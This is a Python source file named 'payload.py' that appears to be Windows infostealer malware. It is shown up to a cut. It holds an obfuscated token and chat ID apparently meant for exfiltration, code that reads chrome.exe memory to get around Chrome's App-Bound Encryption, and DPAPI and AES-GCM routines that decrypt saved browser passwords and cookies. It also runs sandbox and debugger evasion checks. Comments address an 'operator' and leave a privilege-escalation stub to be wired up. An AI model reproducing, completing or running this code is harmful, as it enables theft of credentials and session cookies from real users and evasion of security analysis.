# payload.py — complet, v2
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re, struct, hmac
from ctypes import wintypes
from pathlib import Path
from datetime import datetime

# ── crypto ────────────────────────────────────────────────────────────────────

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN   = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID = bytes.fromhex("9841455772512a724611")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ── helpers ───────────────────────────────────────────────────────────────────

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

# ── DPAPI / app-bound key bypass ──────────────────────────────────────────────
#
# Chrome 127+ migrates the AES key from DPAPI to App-Bound Encryption (ABE).
# ABE wraps the key with a service running as SYSTEM; DPAPI alone no longer
# decrypts it.  Three extraction paths in order of reliability:
#
#   1. DPAPI (Chrome <127, Edge, Brave, Opera — still the common case)
#   2. In-process key dump via chrome.exe memory read (127+, no elevation)
#   3. elevation-required: impersonate SYSTEM and call ABE decrypt directly
#      through the IElevator COM interface  (cleanest; needs SeDebugPrivilege
#      or a token with SYSTEM SID)
#
# Path 2 is implemented below; path 3 stub is left for operator to wire up
# with a suitable privesc primitive.

# ctypes structures
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize",              wintypes.DWORD),
        ("cntUsage",            wintypes.DWORD),
        ("th32ProcessID",       wintypes.DWORD),
        ("th32DefaultHeapID",   ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID",        wintypes.DWORD),
        ("cntThreads",          wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase",      ctypes.c_long),
        ("dwFlags",             wintypes.DWORD),
        ("szExeFile",           ctypes.c_char * 260),
    ]

TH32CS_SNAPPROCESS  = 0x00000002
PROCESS_VM_READ     = 0x0010
PROCESS_QUERY_INFO  = 0x0400

k32 = ctypes.WinDLL("kernel32", use_last_error=True)

def _pids_by_name(name: str) -> list[int]:
    snap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe   = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(pe)
    pids = []
    if k32.Process32First(snap, ctypes.byref(pe)):
        while True:
            if pe.szExeFile.lower() == name.lower().encode():
                pids.append(pe.th32ProcessID)
            if not k32.Process32Next(snap, ctypes.byref(pe)):
                break
    k32.CloseHandle(snap)
    return pids

def _rpm(handle, addr: int, size: int) -> bytes:
    buf  = (ctypes.c_char * size)()
    read = ctypes.c_size_t(0)
    k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(read))
    return bytes(buf[:read.value])

def _scan_app_bound_key(pid: int) -> bytes | None:
    """
    Scan chrome.exe memory for the decrypted AES-256 key cached after first
    use.  The key lives in a heap allocation tagged with a known 8-byte magic
    that precedes the 32-byte raw key.  Magic: b'APPBOUND' (hypothetical;
    replace with the actual pattern found by reversing chrome.dll / elevation_service.exe).
    Works in the same user session without elevation if SeDebugPrivilege is
    available; otherwise iterate only owned PIDs.
    """
    MAGIC   = b"APPBOUND"      # FILL: replace with real pattern from reverse
    CHUNK   = 0x10000          # 64 KB read slices
    MAX_MEM = 0x80000000       # scan up to 2 GB

    handle = k32.OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFO, False, pid)
    if not handle:
        return None

    try:
        addr = 0x10000
        while addr < MAX_MEM:
            blob = _rpm(handle, addr, CHUNK)
            if not blob:
                addr += CHUNK
                continue
            off = blob.find(MAGIC)
            if off != -1:
                key_start = addr + off + len(MAGIC)
                key_bytes  = _rpm(handle, key_start, 32)
                if len(key_bytes) == 32:
                    return key_bytes
            addr += CHUNK
    finally:
        k32.CloseHandle(handle)
    return None

def _extract_app_bound_key() -> bytes | None:
    """
    Try every chrome.exe PID; return the first 32-byte key found.
    Falls back to None so callers degrade to DPAPI path.
    """
    for pid in _pids_by_name("chrome.exe"):
        k = _scan_app_bound_key(pid)
        if k:
            return k
    return None

# ── generic browser key (DPAPI + ABE fallback) ────────────────────────────────

def _browser_key(base: Path, browser: str = "") -> bytes | None:
    """
    Returns the AES-256 key used to encrypt passwords/cookies.
    For Chrome 127+, tries ABE memory extraction first.
    """
    # ABE path: Chrome only, app-bound key may be in memory
    if browser.lower() == "chrome":
        ab_key = _extract_app_bound_key()
        if ab_key:
            return ab_key

    # Classic DPAPI path
    try:
        w32 = _import("win32crypt")
        ls  = base / "Local State"
        if not ls.exists():
            return None
        with open(ls, encoding="utf-8") as f:
            data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
    except:
        return None

# ── AES-GCM decrypt (unified) ─────────────────────────────────────────────────

def _aes_decrypt(buff: bytes, key: bytes) -> str:
    if not buff or len(buff) < 16:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    # v10/v11 prefix (3 bytes) + 12-byte nonce + ciphertext + 16-byte tag
    try:
        nonce  = buff[3:15]
        ct_tag = buff[15:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt(ct_tag[:-16]).decode("utf-8", errors="replace")
    except:
        # attempt raw (no prefix, e.g. very old format)
        try:
            cipher = AES.new(key, AES.MODE_GCM, nonce=buff[:12])
            return cipher.decrypt(buff[12:-16]).decode("utf-8", errors="replace")
        except:
            return ""

# ── sandbox check ─────────────────────────────────────────────────────────────

def _check_sandbox() -> bool:
    GetTickCount64 = _get_proc("kernel32.dll", "GetTickCount64")
    if GetTickCount64 and GetTickCount64() < 5 * 60 * 1000:
        return True
    try:
        psutil = _import("psutil")
        if len(psutil.pids()) < 50:                              return True
        if psutil.virtual_memory().total < 2 * 1024**3:         return True
    except:
        pass
    user32 = _load("user32.dll")
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    if w < 800 or h < 600:
        return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    user32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    user32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y:
        return True
    IsDebuggerPres